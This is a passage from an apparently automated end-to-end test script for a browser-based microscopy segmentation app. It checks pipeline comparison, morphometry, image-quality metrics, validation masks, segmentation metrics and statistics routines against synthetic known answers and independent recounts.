  await pageA.getByRole('button', { name: 'Run all 10 pipelines' }).click();
  await pageA.waitForFunction(() => document.querySelectorAll('ul[aria-label="Pipeline results"] > li').length >= 10, null, { timeout: 170000 });
  const table = pageA.locator('table:has(caption:has-text("Pipeline comparison"))');
  const rows = await table.locator('tbody tr').evaluateAll(trs => trs.map(tr => [...tr.cells].map(c => c.innerText.trim())));
  const head = await table.locator('thead th').allInnerTexts();
  assert(rows.length >= 10, `${rows.length} pipelines compared`);
  const names = rows.map(r => r[0]);
  const families = new Set(names.map(n => (/^(Global|Otsu|Triangle|Adaptive mean|Adaptive Gaussian)/.exec(n) || [])[1]).filter(Boolean));
  assert(families.size >= 3, `distinct threshold families in the comparison: ${[...families].join(', ')}`);
  assert([...families].length === 5, `expected 5 threshold families, got ${[...families].join(', ')}`);
  assert(names.some(n => /Watershed/.test(n)) && names.some(n => /Connected components/.test(n)), 'both instance-separation methods present');
  const text = await pageA.locator('#view').innerText();
  assert(/Dice \d\.\d{3}/.test(text) && /Object F1 \d\.\d{3}/.test(text), 'each pipeline is scored against the reference mask');
  const counts = await pageA.locator('ul[aria-label="Pipeline results"] > li').evaluateAll(lis => lis.map(l => (/(\d+) objects/.exec(l.innerText) || [])[1]).map(Number));
  assert(counts.length >= 10 && counts.every(c => c >= 0), 'object counts present for every pipeline');
  const f1 = [...text.matchAll(/Object F1 (\d\.\d{3})/g)].map(m => Number(m[1]));
  assert(new Set(f1).size >= 3, `pipelines give different object F1 on this image (${[...new Set(f1)].join(', ')}), i.e. they are genuinely different methods`);
  assert(/One image is not a validation/.test(text), 'one-image caveat displayed');
  const learn = await pageA.evaluate(async () => { location.hash = '#/learn/segmentation'; await new Promise(r => setTimeout(r, 400)); return document.querySelector('#view').innerText; });
  assert(/Otsu/.test(learn) && /Triangle/.test(learn) && /[Ww]atershed/.test(learn) && /adaptive/i.test(learn), 'in-app Learn > segmentation documents Otsu, Triangle, adaptive, watershed');
  return `SYNTHETIC touching_s1.png: ${rows.length} pipelines (5 threshold families x {connected components, watershed}); counts ${counts.join(',')}; object F1 ${f1.join(',')}; columns: ${head.join(' | ')}`;
}, { needs: ['X0'] });

check('A7', 'Cellular morphometry works (areas recounted independently from the stored labels; analytic disc r=20; CSV export)', async () => {
  // (1) analytic known input: one SYNTHETIC disc of radius 20 px on a dark background, uploaded through the UI
  const disc = path.join(TMP, 'disc_r20.png');
  fs.writeFileSync(disc, makePng(200, 200, (x, y) => ((x - 100) ** 2 + (y - 100) ** 2 <= 400 ? 200 : 20)));
  await A.route(`#/project/${state.pid}`);
  await pageA.locator('input[type=file]').first().setInputFiles(disc);
  await pageA.getByRole('link', { name: 'disc_r20.png' }).first().waitFor({ timeout: 30000 });
  const dimg = await A.imageByName('disc_r20.png');
  await A.route(`#/analyze/${dimg.id}`); await A.waitReady();
  const n = await A.runAnalysis();
  await pageA.getByRole('button', { name: /^Save (to archive|as new analysis)$/ }).click();
  await pageA.locator('#view').getByText(/^Saved as analysis #/).waitFor({ timeout: 15000 });
  const rec = await A.dbCall(async id => { const db = await import('/js/db.js'); const l = await db.listAnalyses({ imageId: id }); return l[l.length - 1].objects; }, dimg.id);
  assert(n === 1 && rec.length === 1, `one disc -> one object (got ${n})`);
  const o = rec[0], trueArea = Math.PI * 400;
  assert(Math.abs(o.area - trueArea) / trueArea < 0.05, `area ${o.area} vs pi*r^2 = ${trueArea.toFixed(1)} (within 5%)`);
  assert(Math.abs(o.eqDiameter - 40) / 40 < 0.03, `equivalent diameter ${o.eqDiameter} vs 40`);
  assert(o.circularity > 0.8 && o.circularity < 1.15, `circularity ${o.circularity} for a disc`);
  assert(Math.abs(o.cx - 100) < 1 && Math.abs(o.cy - 100) < 1, `centroid (${o.cx}, ${o.cy}) vs (100, 100)`);
  assert(o.aspectRatio < 1.1 && o.solidity > 0.95, `aspect ${o.aspectRatio}, solidity ${o.solidity}`);
  // (2) a real analysis: every area equals an independent pixel recount of the stored labels; perimeter obeys the isoperimetric inequality
  const bimg = state['id:baseline_s1.png'];
  await A.route(`#/analyze/${bimg}`); await A.waitReady();
  const nb = await A.runAnalysis();
  await pageA.getByRole('button', { name: /^Save (to archive|as new analysis)$/ }).click();
  await pageA.locator('#view').getByText(/^Saved as analysis #/).waitFor({ timeout: 15000 });
  const chk = await A.dbCall(async id => {
    const db = await import('/js/db.js'), L = await import('/js/labels.js');
    const l = await db.listAnalyses({ imageId: id }); const a = l[l.length - 1];
    const lab = (await L.pngBlobToLabels(a.labelsBlob, { mode: 'rgb24' })).labels;
    const area = new Map(); for (const v of lab) if (v > 0) area.set(v, (area.get(v) || 0) + 1);
    let mismatch = 0, iso = 0;
    for (const o of a.objects) { if (area.get(o.id) !== o.area) mismatch++; if (o.perimeter + 1e-6 < 2 * Math.sqrt(Math.PI * o.area) * 0.97) iso++; }
    return { n: a.objects.length, labelObjects: area.size, mismatch, iso, scale: a.scale, fields: Object.keys(a.objects[0]) };
  }, bimg);
  assert(chk.n === nb && chk.labelObjects === chk.n && chk.mismatch === 0 && chk.iso === 0, `object table vs recount: ${JSON.stringify(chk)}`);
  // (3) Morphometry page: table rows == count, histogram, CSV export
  await A.route(`#/morphometry/${bimg}`); await A.waitReady();
  const objTable = pageA.locator('table:has(caption:has-text("Units:"))');
  await objTable.waitFor();
  const rows = await objTable.locator('tbody tr').count();
  assert(rows === nb, `Morphometry shows ${rows} rows for ${nb} objects`);
  const csvFile = await A.download(() => pageA.getByRole('button', { name: 'Export CSV' }).click());
  const csv = fs.readFileSync(csvFile, 'utf8').trim().split('\n');
  assert(csv.length - 1 === nb, `CSV has ${csv.length - 1} data rows for ${nb} objects`);
  assert(/area/i.test(csv[0]) && /perimeter/i.test(csv[0]) && /circularity/i.test(csv[0]), `CSV header: ${csv[0]}`);
  return `disc r=20 (SYNTHETIC): area ${o.area} vs ${trueArea.toFixed(1)}, d_eq ${o.eqDiameter.toFixed(2)} vs 40, circularity ${o.circularity.toFixed(3)}, centroid (${o.cx.toFixed(1)}, ${o.cy.toFixed(1)}); baseline_s1: ${nb} objects, all areas == pixel recount of stored labels, perimeter >= isoperimetric bound; fields ${chk.fields.join(',')}; CSV ${csv.length - 1} rows`;
}, { needs: ['X0'] });


check('A8', 'Image-quality analysis works (known inputs: noise sigma ordering, blur lowers sharpness, clipping reported; UI table)', async () => {
  await A.route(`#/qc/${state.pid}`); await A.waitReady();
  await pageA.getByRole('button', { name: 'Measure quality of all images' }).click();
  await pageA.locator('#view').getByText(/^Measured \d+ images\.$/).waitFor({ timeout: 120000 });
  const table = pageA.locator('table:has(caption:has-text("Quality metrics"))');
  const head = await table.locator('thead th').allInnerTexts();
  const rows = await table.locator('tbody tr').evaluateAll(trs => trs.map(tr => [...tr.cells].map(c => c.innerText.replace(/◆|Synthetic/g, '').trim())));
  const col = re => head.findIndex(h => re.test(h));
  const cLap = col(/Laplacian/), cNoise = col(/Noise/), cSat = col(/Saturated/), cZero = col(/At zero/), cRank = col(/Focus rank/);
  assert([cLap, cNoise, cSat, cZero, cRank].every(c => c >= 0), `QC columns present: ${head.join(' | ')}`);
  const by = Object.fromEntries(rows.map(r => [r[0], { lap: Number(r[cLap].replace(/,/g, '')), noise: Number(r[cNoise]), sat: Number(r[cSat]), zero: Number(r[cZero]), rank: Number(r[cRank]) }]));
  for (const n of ['baseline_s1.png', 'noisy_s1.png', 'very-noisy_s1.png', 'blurred_s1.png']) assert(by[n] && Number.isFinite(by[n].noise) && Number.isFinite(by[n].lap), `QC row for ${n}: ${JSON.stringify(by[n])}`);
  // independent ground truth: the generator's recorded background noise (MANIFEST bg_sd, SYNTHETIC); the app's estimate must order the images the same way
  const man = Object.fromEntries(JSON.parse(fs.readFileSync(path.join(ROOT, 'samples', 'MANIFEST.json'), 'utf8')).images.map(i => [i.file, i]));
  const order = ['baseline_s1.png', 'noisy_s1.png', 'very-noisy_s1.png'];
  assert(man[order[0]].bg_sd < man[order[1]].bg_sd && man[order[1]].bg_sd < man[order[2]].bg_sd, `generator noise order in MANIFEST: ${order.map(n => man[n].bg_sd)}`);
  assert(by[order[0]].noise < by[order[1]].noise && by[order[1]].noise < by[order[2]].noise, `estimated noise sigma follows the generated noise: ${order.map(n => by[n].noise).join(' < ')}`);
  assert(by['blurred_s1.png'].lap < by['baseline_s1.png'].lap, `Laplacian variance of the blurred image (${by['blurred_s1.png'].lap}) < sharp baseline (${by['baseline_s1.png'].lap})`);
  assert(by['very-noisy_s1.png'].zero > 5 && by['baseline_s1.png'].zero < 1, `clipping at 0 reported: very-noisy ${by['very-noisy_s1.png'].zero}% vs baseline ${by['baseline_s1.png'].zero}%`);
  const text = await pageA.locator('#view').innerText();
  assert(/possible issue/i.test(text) && !/\b(is|are|looks?) (blurry|out of focus)\b/i.test(text), 'issues are worded as "possible", never as a blur verdict');
  return `SYNTHETIC samples, ${rows.length} images: noise sigma baseline ${by['baseline_s1.png'].noise} < noisy ${by['noisy_s1.png'].noise} < very-noisy ${by['very-noisy_s1.png'].noise} (generator bg_sd ${order.map(n => man[n].bg_sd).join(' < ')}); Laplacian variance blurred ${by['blurred_s1.png'].lap} < baseline ${by['baseline_s1.png'].lap}; clipped-at-0 very-noisy ${by['very-noisy_s1.png'].zero}%. Observation [R]: Laplacian variance also rises with noise (very-noisy ranks "sharpest", rank ${by['very-noisy_s1.png'].rank}); the UI calls focus a "possible issue" heuristic only`;
}, { needs: ['X0'] });

check('A9', 'Results are visualized (overlay outlines, label colours, SVG histogram with axes/units, data-table alternative)', async () => {
  await A.route(`#/analyze/${state['id:dense_s1.png']}`); await A.waitReady();
  const n = await A.runAnalysis();
  await pageA.getByRole('button', { name: /^Save (to archive|as new analysis)$/ }).click();
  await pageA.locator('#view').getByText(/^Saved as analysis #/).waitFor({ timeout: 15000 });
  const alpha = await pageA.evaluate(() => { const c = document.querySelector('.viewer__layer--overlay'); const d = c.getContext('2d').getImageData(0, 0, c.width, c.height).data; let k = 0; for (let i = 3; i < d.length; i += 4) if (d[i] > 0) k++; return { k, w: c.width, h: c.height, hidden: c.classList.contains('is-hidden') }; });
  assert(!alpha.hidden && alpha.k > 500, `overlay canvas is shown with ${alpha.k} drawn pixels (outlines of ${n} objects)`);
  await pageA.getByRole('radio', { name: 'Labels' }).click();
  const cols = await pageA.evaluate(() => { const c = document.querySelector('.viewer__layer--after'); const d = c.getContext('2d').getImageData(0, 0, c.width, c.height).data; const set = new Set(); for (let i = 0; i < d.length; i += 4) if (d[i + 3] > 0) set.add((d[i] << 16) | (d[i + 1] << 8) | d[i + 2]); return set.size; });
  assert(cols >= 6, `label view uses ${cols} distinct colours for ${n} objects`);
  await A.route(`#/morphometry/${state['id:dense_s1.png']}`); await A.waitReady();
  const fig = pageA.locator('figure.chart').first(); await fig.waitFor();
  const info = await fig.evaluate(f => { const s = f.querySelector('svg'); return { role: s.getAttribute('role'), title: s.querySelector('title').textContent, desc: s.querySelector('desc').textContent, bars: s.querySelectorAll('rect.chart__bar').length, texts: [...s.querySelectorAll('text')].map(t => t.textContent), table: !!f.querySelector('details table') }; });
  assert(info.role === 'img' && info.title && info.desc.length > 20, `SVG chart has role=img, title and description: ${info.title}`);
  assert(info.bars >= 3, `${info.bars} histogram bars`);
  assert(info.texts.some(t => /Area \(px²\)/.test(t)) && info.texts.some(t => /count/i.test(t)), `axis labels with units: ${info.texts.filter(t => /[A-Za-z]/.test(t)).join(' / ')}`);
  assert(info.table, 'data-table alternative for the chart present');
  return `SYNTHETIC dense_s1.png: ${n} objects; overlay canvas ${alpha.k} outline pixels; label view ${cols} colours; histogram SVG: ${info.bars} bars, axis "${info.texts.filter(t => /\(/.test(t)).join(', ')}", role=img + <title>/<desc> + data table. (SuperPlot SVG: see A12b)`;
}, { needs: ['X0'] });

check('A10', 'Annotations and reference masks can be used for validation (import 24-bit label, grey-value and binary PNG masks through the UI)', async () => {
  const dense = state['id:touching_s1.png'];
  await A.route(`#/validate/${dense}`); await A.waitReady();
  const variants = await pageA.evaluate(async () => {
    const L = await import('/js/labels.js'); const r = await (await fetch('/samples/synthetic/touching_s1_labels.png')).blob(); const g = await L.pngBlobToLabels(r, { mode: 'rgb24' });
    const png = async (fn) => { const c = new OffscreenCanvas(g.width, g.height); const x = c.getContext('2d'); const id = x.createImageData(g.width, g.height); for (let i = 0; i < g.labels.length; i++) { const v = fn(g.labels[i]); id.data[4 * i] = v[0]; id.data[4 * i + 1] = v[1]; id.data[4 * i + 2] = v[2]; id.data[4 * i + 3] = 255; } x.putImageData(id, 0, 0); return Array.from(new Uint8Array(await (await c.convertToBlob({ type: 'image/png' })).arrayBuffer())); };
    let maxId = 0; const ids = new Set(); for (const v of g.labels) if (v > 0) ids.add(v);
    return { n: ids.size, w: g.width, h: g.height, maxId: Math.max(...ids), grey: ids.size <= 255 ? await png(v => [v, v, v]) : null, binary: await png(v => (v > 0 ? [255, 255, 255] : [0, 0, 0])), rgb: await png(v => [v & 255, (v >> 8) & 255, (v >> 16) & 255]) };
  });
  assert(variants.grey, 'grey-value variant possible');
  const imports = {};
  for (const [kind, bytes] of [['rgb24', variants.rgb], ['grey', variants.grey], ['binary', variants.binary]]) {
    const nBefore = await A.dbCall(async id => (await (await import('/js/db.js')).listAnnotations(id)).length, dense);
    await pageA.locator('#val-file').setInputFiles({ name: `ref-${kind}.png`, mimeType: 'image/png', buffer: Buffer.from(bytes) });
    for (let i = 0; i < 200; i++) { if ((await A.dbCall(async id => (await (await import('/js/db.js')).listAnnotations(id)).length, dense)) > nBefore) break; await pageA.waitForTimeout(100); }
    const rec = await A.dbCall(async id => { const db = await import('/js/db.js'), L = await import('/js/labels.js'); const l = (await db.listAnnotations(id)).sort((x, y) => String(x.created).localeCompare(String(y.created))); const a = l[l.length - 1]; const lab = (await L.pngBlobToLabels(a.labelsBlob, { mode: 'rgb24' })).labels; const ids = new Set(); for (const v of lab) if (v > 0) ids.add(v); return { source: a.source, note: a.note, w: a.width, h: a.height, n: ids.size, size: a.labelsBlob.size, sha: a.labelsSha256 }; }, dense);
    imports[kind] = rec;
  }
  assert(imports.rgb24.n === variants.n && imports.rgb24.source === 'imported' && imports.rgb24.w === variants.w, `24-bit label PNG keeps all ${variants.n} instances: ${JSON.stringify(imports.rgb24)}`);
  assert(imports.grey.n === variants.n, `grey-value PNG: one grey value per object -> ${imports.grey.n} of ${variants.n}`);
  assert(imports.binary.n >= 1 && imports.binary.n < variants.n && /binary mask|connected/i.test(imports.binary.note || ''), `binary PNG converted by connected components: ${imports.binary.n} objects (< ${variants.n}: touching objects merge) note "${imports.binary.note}"`);
  const opts = await pageA.locator('#val-ref option').allInnerTexts();
  assert(opts.filter(o => /Annotation #/.test(o)).length >= 4, `reference dropdown lists the stored references: ${opts.join(' | ')}`);
  return `SYNTHETIC touching_s1 reference (${variants.n} objects) re-imported through the Validate "Import a PNG mask" input as 24-bit labels (${imports.rgb24.n} objects), grey-value (${imports.grey.n}) and binary (${imports.binary.n} after 8-connected components, touching objects merged, user is told); stored in the annotations store with source "imported" + SHA-256; all offered as "Reference mask" in Validate`;
}, { needs: ['X0'] });

check('A11', 'Segmentation metrics are calculated correctly (analytic known answers; UI == js/validation.js == independent recount; identical mask -> 1)', async () => {
  // (1) analytic known answers on the library
  const lib = await pageA.evaluate(async () => {
    const V = await import('/js/validation.js'); const N = 64;
    const sq = (x0, y0, s, id = 1) => { const a = new Int32Array(N * N); for (let y = y0; y < y0 + s; y++) for (let x = x0; x < x0 + s; x++) a[y * N + x] = id; return a; };
    const a = sq(10, 10, 20), b = sq(20, 10, 20);                     // 20x20 squares shifted by 10 px: |A|=|B|=400, |A∩B|=200
    const half = V.evaluate(a, b, { width: N, height: N }), same = V.evaluate(a, a, { width: N, height: N }), disjoint = V.evaluate(sq(2, 2, 10), sq(40, 40, 10), { width: N, height: N });
    const two = new Int32Array(N * N); for (let y = 10; y < 30; y++) { for (let x = 10; x < 20; x++) two[y * N + x] = 1; for (let x = 20; x < 30; x++) two[y * N + x] = 2; }
    const merged = V.evaluate(sq(10, 10, 20), two, { width: N, height: N });
    return { half: { dice: half.dice, iou: half.iou, objTP: half.objTP }, same: { dice: same.dice, iou: same.iou, objF1: same.objF1, dsb: same.dsb }, disjoint: { dice: disjoint.dice, iou: disjoint.iou, objF1: disjoint.objF1 }, merged: { merges: merged.merges, objTP: merged.objTP, countError: merged.countError } };
  });
  const near = (x, y) => Math.abs(x - y) < 1e-12;
  assert(near(lib.half.dice, 0.5) && near(lib.half.iou, 1 / 3), `half-overlap squares: Dice ${lib.half.dice} (2*200/800 = 0.5), IoU ${lib.half.iou} (200/600 = 1/3)`);
  assert(lib.half.objTP === 0, 'IoU 1/3 < 0.5 -> not an object match');
  assert(near(lib.same.dice, 1) && near(lib.same.iou, 1) && near(lib.same.objF1, 1) && near(lib.same.dsb, 1), `identical masks -> 1: ${JSON.stringify(lib.same)}`);
  assert(lib.disjoint.dice === 0 && lib.disjoint.iou === 0 && lib.disjoint.objF1 === 0, `disjoint masks -> 0: ${JSON.stringify(lib.disjoint)}`);
  assert(lib.merged.merges === 1 && lib.merged.objTP === 0 && lib.merged.countError === -1, `one prediction covering two references: merge counted, strict IoU>0.5 gives no double match: ${JSON.stringify(lib.merged)}`);
  // (2) UI numbers == library == independent recount, on a real analysis and two imported references (identical, shifted by 4 px)
  const bimg = state['id:baseline_s1.png'];
  await A.route(`#/validate/${bimg}`); await A.waitReady();
  const readUI = async () => { const t = await pageA.locator('table:has(caption:has-text("Metrics:"))').innerText(); const g = re => Number((re.exec(t) || [])[1]); return { dice: g(/Dice \(pixel overlap\)\s+(\d\.\d{3})/), iou: g(/IoU \(pixel overlap\)\s+(\d\.\d{3})/), objF1: g(/Object F1 \(IoU > 0\.5\)\s+(\d\.\d{3})/), objPrecision: g(/Object precision\s+(\d\.\d{3})/), objRecall: g(/Object recall\s+(\d\.\d{3})/), dsb: g(/DSB score[^\n]*?\s(\d\.\d{3})\s*$/m), countPred: g(/Objects in analysis\s+(\d+)/), countRef: g(/Objects in reference\s+(\d+)/) }; };
  await pageA.locator('table:has(caption:has-text("Metrics:"))').waitFor({ timeout: 30000 });
  const ui0 = await readUI();
  const compare = refSel => pageA.evaluate(async sel => {
    const db = await import('/js/db.js'), L = await import('/js/labels.js'), V = await import('/js/validation.js');
    const id = document.getElementById('val-pred').value, rid = document.getElementById('val-ref').value;
    const a = (await db.listAnalyses({ imageId: sel })).find(x => x.id === id), r = (await db.listAnnotations(sel)).find(x => x.id === rid);
    const P = (await L.pngBlobToLabels(a.labelsBlob, { mode: 'rgb24' })).labels, R = (await L.pngBlobToLabels(r.labelsBlob, { mode: 'rgb24' })).labels;
    const lib = V.evaluate(P, R, { width: a.width, height: a.height });
    // independent recount (own code, same published definitions: Dice 1945 / Jaccard 1912; object match IoU strictly > 0.5)
    let tp = 0, fp = 0, fn = 0; const pa = new Map(), ra = new Map(), co = new Map();
    for (let i = 0; i < P.length; i++) { const p = P[i] > 0 ? P[i] : 0, q = R[i] > 0 ? R[i] : 0; if (p) pa.set(p, (pa.get(p) || 0) + 1); if (q) ra.set(q, (ra.get(q) || 0) + 1); if (p && q) { tp++; const k = p * 16777216 + q; co.set(k, (co.get(k) || 0) + 1); } else if (p) fp++; else if (q) fn++; }
    let m = 0; for (const [k, inter] of co) { const p = Math.floor(k / 16777216), q = k % 16777216; if (inter / (pa.get(p) + ra.get(q) - inter) > 0.5) m++; }
    const prec = m / pa.size, rec = m / ra.size;
    return { lib: { dice: lib.dice, iou: lib.iou, objF1: lib.objF1, objPrecision: lib.objPrecision, objRecall: lib.objRecall, dsb: lib.dsb, countPred: lib.countPred, countRef: lib.countRef }, ind: { dice: 2 * tp / (2 * tp + fp + fn), iou: tp / (tp + fp + fn), objF1: 2 * prec * rec / (prec + rec || 1), objPrecision: prec, objRecall: rec, countPred: pa.size, countRef: ra.size }, w: a.width, h: a.height };
  }, bimg);
  const r3 = x => Math.round(x * 1000) / 1000, same3 = (u, o) => Object.keys(o).every(k => k === 'dsb' || Math.abs(u[k] - r3(o[k])) < 1e-9);
  const c0 = await compare();
  assert(same3(ui0, c0.lib) && Math.abs(ui0.dsb - r3(c0.lib.dsb)) < 1e-9, `UI (synthetic ground truth) ${JSON.stringify(ui0)} vs js/validation.js ${JSON.stringify(c0.lib)}`);
  assert(['dice', 'iou', 'objF1', 'objPrecision', 'objRecall', 'countPred', 'countRef'].every(k => Math.abs(c0.lib[k] - c0.ind[k]) < 1e-9), `js/validation.js vs independent recount: ${JSON.stringify(c0.lib)} vs ${JSON.stringify(c0.ind)}`);
  const importMask = async fnBody => {
    const bytes = await pageA.evaluate(async (shift) => {
      const db = await import('/js/db.js'), L = await import('/js/labels.js');
      const id = document.getElementById('val-pred').value; const sel = (await db.listImages((await db.listProjects())[0].id)); void sel;
      const a = (await db.listAnalyses({ imageId: location.hash.split('/')[2] })).find(x => x.id === id);
      const P = (await L.pngBlobToLabels(a.labelsBlob, { mode: 'rgb24' })).labels, W = a.width, H = a.height, out = new Int32Array(P.length);
      for (let y = 0; y < H; y++) for (let x = 0; x < W; x++) { const sx = x - shift; if (sx >= 0 && sx < W) out[y * W + x] = P[y * W + sx]; }
      return Array.from(new Uint8Array(await (await L.labelsToPngBlob(out, W, H)).arrayBuffer()));
    }, fnBody);
    const prev = await pageA.evaluate(() => document.querySelector('table')?.caption?.textContent || '');
    await pageA.locator('#val-file').setInputFiles({ name: `ref-shift${fnBody}.png`, mimeType: 'image/png', buffer: Buffer.from(bytes) });
    await pageA.waitForFunction(p => { const c = document.querySelector('table')?.caption?.textContent || ''; return c.includes('Annotation #') && c !== p; }, prev, { timeout: 20000 });
  };
  await importMask(0);
  const uiId = await readUI(); const cId = await compare();
  assert(uiId.dice === 1 && uiId.iou === 1 && uiId.objF1 === 1 && uiId.objPrecision === 1 && uiId.objRecall === 1 && uiId.countPred === uiId.countRef, `analysis vs an identical imported mask: ${JSON.stringify(uiId)}`);
  assert(/Merges[^\n]*\s0\s*$/m.test(await pageA.locator('table:has(caption:has-text("Metrics:"))').innerText()), 'identical mask: 0 merges');
  await importMask(4);
  const uiS = await readUI(); const cS = await compare();
  assert(uiS.dice < 1 && uiS.dice > 0.5, `4 px shift lowers Dice below 1: ${uiS.dice}`);
  assert(same3(uiS, cS.lib) && ['dice', 'iou', 'objF1', 'objPrecision', 'objRecall'].every(k => Math.abs(cS.lib[k] - cS.ind[k]) < 1e-9), `shifted: UI ${JSON.stringify(uiS)} == validation.js == independent ${JSON.stringify(cS.ind)}`);
  assert(Math.abs(uiS.dice - 2 * uiS.iou / (1 + uiS.iou)) < 2e-3, `identity Dice = 2J/(1+J): ${uiS.dice} vs ${(2 * uiS.iou / (1 + uiS.iou)).toFixed(4)}`);
  return `analytic: half-overlap squares Dice ${lib.half.dice} / IoU ${lib.half.iou.toFixed(6)}; identical -> 1; disjoint -> 0; merge counted once. SYNTHETIC baseline_s1: UI vs synthetic ground truth Dice ${ui0.dice}, IoU ${ui0.iou}, object F1 ${ui0.objF1}, DSB ${ui0.dsb} == js/validation.js == independent recount (pixel + strict IoU>0.5 matching); identical imported mask Dice ${uiId.dice} F1 ${uiId.objF1}; 4 px shifted mask Dice ${uiS.dice} IoU ${uiS.iou} F1 ${uiS.objF1} (identity Dice = 2J/(1+J) holds)`;
}, { needs: ['A7'] });


// ---- shared helpers for the metadata / statistics / reproducibility checks
const inspector = (page = pageA) => page.locator('section[aria-labelledby="meta-h"]');
async function setMetaViaUI(imageName, fields, { modalityIndex = null } = {}, env = null) {
  const { page, app, pid } = env || { page: pageA, app: A, pid: state.pid };
  await app.route(`#/project/${pid}`);
  const cb = page.getByRole('checkbox', { name: `Select ${imageName} for metadata editing` });
  await cb.check();
  await inspector(page).getByRole('button', { name: 'Save metadata' }).waitFor();
  for (const [label, val] of Object.entries(fields)) await inspector(page).getByLabel(label, { exact: true }).fill(val);
  if (modalityIndex !== null) await inspector(page).getByLabel('Modality', { exact: true }).selectOption({ index: modalityIndex });
  await inspector(page).getByRole('button', { name: 'Save metadata' }).click();
  await page.getByText('Metadata saved for 1 image.').first().waitFor({ timeout: 15000 });
  await cb.uncheck();
}
const saveAnalysisUI = async () => { await pageA.getByRole('button', { name: /^Save (to archive|as new analysis)$/ }).click(); await pageA.locator('#view').getByText(/^Saved as analysis #/).waitFor({ timeout: 15000 }); };
/** Independent statistics (own code; Student t tail by Simpson integration after u = 1/(1+x)); NOT js/stats.js. */
const lg = z => { let acc = 0; while (z < 30) { acc -= Math.log(z); z += 1; } return acc + (z - 0.5) * Math.log(z) - z + 0.5 * Math.log(2 * Math.PI) + 1 / (12 * z) - 1 / (360 * z ** 3) + 1 / (1260 * z ** 5); };
function tTailTwoSided(t, nu) {
  const c = Math.exp(lg((nu + 1) / 2) - lg(nu / 2)) / Math.sqrt(nu * Math.PI), f = x => c * (1 + x * x / nu) ** (-(nu + 1) / 2);
  const u0 = 1 / (1 + Math.abs(t)), N = 400000, hh = u0 / N; let sum = 0;
  const g = u => (u === 0 ? 0 : f(1 / u - 1) / (u * u));
  for (let i = 0; i <= N; i++) sum += g(i * hh) * (i === 0 || i === N ? 1 : i % 2 ? 4 : 2);
  return 2 * (sum * hh / 3);
}
const meanOf = x => x.reduce((s, v) => s + v, 0) / x.length, varOf = x => { const m = meanOf(x); return x.reduce((s, v) => s + (v - m) ** 2, 0) / (x.length - 1); };
function welchIndep(a, b) { const va = varOf(a) / a.length, vb = varOf(b) / b.length, se = Math.sqrt(va + vb), t = (meanOf(a) - meanOf(b)) / se, df = (va + vb) ** 2 / (va ** 2 / (a.length - 1) + vb ** 2 / (b.length - 1)); return { diff: meanOf(a) - meanOf(b), t, df, p: tTailTwoSided(t, df) }; }
function hedgesIndep(a, b) { const sp = Math.sqrt(((a.length - 1) * varOf(a) + (b.length - 1) * varOf(b)) / (a.length + b.length - 2)), d = (meanOf(a) - meanOf(b)) / sp; return d * (1 - 3 / (4 * (a.length + b.length) - 9)); }
function mwExactIndep(a, b) {   // brute-force enumeration of all C(N, n1) rank assignments (mid-ranks), two-sided
  const all = [...a, ...b], N = all.length, n1 = a.length, rk = all.map(v => { const less = all.filter(x => x < v).length, eq = all.filter(x => x === v).length; return less + (eq + 1) / 2; });
  const R1 = rk.slice(0, n1).reduce((s, v) => s + v, 0), E = n1 * (N + 1) / 2; let ext = 0, tot = 0;
  const rec = (st, left, sum) => { if (left === 0) { tot++; if (Math.abs(sum - E) >= Math.abs(R1 - E) - 1e-9) ext++; return; } for (let i = st; i <= N - left; i++) rec(i + 1, left - 1, sum + rk[i]); };
  rec(0, n1, 0); return ext / tot;
}
const medianOf = x => { const s = [...x].sort((p, q) => p - q), m = s.length >> 1; return s.length % 2 ? s[m] : (s[m - 1] + s[m]) / 2; };

check('A12', 'Quantitative statistics are documented (in-app page + docs; assumptions, replicates, tests) AND js/stats.js reproduces independent known values', async () => {
  const doc = fs.readFileSync(path.join(ROOT, 'docs', '10-statistics-and-quantitative-analysis.md'), 'utf8');
  for (const k of ['pseudoreplication', 'Welch', 'Mann', 'Holm', 'Hedges', 'replicate']) assert(new RegExp(k, 'i').test(doc), `docs/10 mentions ${k}`);
  assert(/\| Situation \| Method \(implemented\) \| Assumptions \|/.test(doc) && /independen/i.test(doc), 'docs/10 section 4 tabulates method + assumptions');
  assert(fs.existsSync(path.join(ROOT, 'docs', '11-experimental-design.md')) && fs.existsSync(path.join(ROOT, 'docs', '22-mathematical-reference.md')), 'docs/11 and docs/22 exist');
  await ensureMain();
  await A.route('#/learn/statistics');
  const txt = await pageA.locator('#view').innerText();
  for (const [k, re] of [['unit of analysis / biological replicate', /biological replicate/i], ['pseudoreplication', /pseudoreplication/i], ['Welch', /Welch/], ['Mann-Whitney', /Mann.Whitney/], ['multiple comparisons', /Holm/], ['segmentation uncertainty excluded', /segmentation uncertainty/i], ['effect size / CI', /Hedges|effect size/i], ['sources', /doi\.org|Lazic|Lord/]]) assert(re.test(txt) || re.test(await pageA.locator('#view').innerHTML()), `in-app Statistics page covers: ${k}`);
  // js/stats.js against hand-verifiable values and independent implementations (Node import: the module is pure ESM)
  const S = await import(path.join(ROOT, 'js', 'stats.js'));
  const near = (x, y, tol, w) => assert(Math.abs(x - y) <= tol, `${w}: ${x} vs expected ${y}`);
  const w1 = S.welch([1, 2, 3], [4, 5, 6]);
  near(w1.t, -3 / Math.sqrt(2 / 3), 1e-12, 'Welch t [1,2,3] vs [4,5,6] = -3/sqrt(2/3)'); near(w1.df, 4, 1e-12, 'Welch df'); near(w1.p, tTailTwoSided(w1.t, 4), 2e-6, 'Welch p vs numerical integration of the t density (nu=4, closed-form density 3/8 (1+x^2/4)^-2.5)');
  near(S.hedgesG([1, 2, 3], [4, 5, 6]).g, -3 * 0.8, 1e-12, 'Hedges g = d * (1 - 3/(4*6-9)) = -3 * 0.8');
  near(S.mannWhitney([1, 2, 3], [4, 5, 6]).p, 2 / 20, 1e-12, 'exact Mann-Whitney p = 2/C(6,3) = 0.1');
  const A2 = [2.1, 3.4, 2.9, 3.8, 4.4], B2 = [5.0, 6.2, 5.5, 7.1, 6.0, 5.8], wi = welchIndep(A2, B2), ws = S.welch(A2, B2);
  near(ws.t, wi.t, 1e-9, 'Welch t (unequal n)'); near(ws.df, wi.df, 1e-9, 'Welch-Satterthwaite df'); near(ws.p, wi.p, 5e-7, 'Welch p (unequal n) vs numerical integration');
  near(S.hedgesG(A2, B2).g, hedgesIndep(A2, B2), 1e-12, 'Hedges g (unequal n)');
  near(S.mannWhitney(A2, B2).p, mwExactIndep(A2, B2), 1e-12, 'exact Mann-Whitney p vs brute-force enumeration of 462 splits');
